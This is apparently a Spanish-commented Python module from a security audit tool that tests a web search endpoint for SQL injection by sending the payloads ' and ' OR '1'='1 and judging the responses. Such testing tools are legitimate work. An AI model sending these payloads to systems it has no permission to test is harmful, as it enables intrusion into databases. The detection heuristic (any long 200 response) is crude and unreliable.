"""
Módulo de Auditoría Web para SAV
--------------------------------
Contiene la lógica para evaluar la resistencia de endpoints web a inyecciones SQL (SQLi).
"""

import requests


def perform_search_sqli_attack(target_ip, search_url, log_callback):
    """Realiza pruebas de inyección SQL (SQLi) mediante parámetros en la URL."""
    log_callback("\n--- [ MÓDULO: AUDITORÍA DE INYECCIÓN SQL ] ---\n", "info")
    
    url = search_url.strip() or f"http://{target_ip}:8080/search"
    
    sql_payloads = {
        "Error-Based Check": "'", 
        "Bypass de Lógica SQL": "' OR '1'='1"
    }
    
    found_vulnerability = False
    for desc, payload in sql_payloads.items():
        log_callback(f"    -> Evaluando ({desc}) con carga: {payload}\n")
        try:
            # Petición GET al endpoint web
            response = requests.get(f"{url}?name={payload}", timeout=7)
            
            # Firmas comunes de vulnerabilidad (Código 500 y errores de sintaxis, o bypass con respuesta grande)
            if (response.status_code == 500 and "syntax" in response.text.lower()) or \
               (response.status_code == 200 and len(response.text) > 250):
                log_callback("[+] ¡VULNERABILIDAD ENCONTRADA!\n", "success")
                found_vulnerability = True
        except requests.exceptions.RequestException as e:
            log_callback(f"[!] Error de comunicación web: {e}\n", "error")
            return

    if found_vulnerability:
        log_callback("\n[+] RESULTADO: El endpoint responde con patrones consistentes de inyección SQL.\n", "success")
    else:
        log_callback("\n[-] RESULTADO: No se detectaron patrones vulnerables obvios.\n")
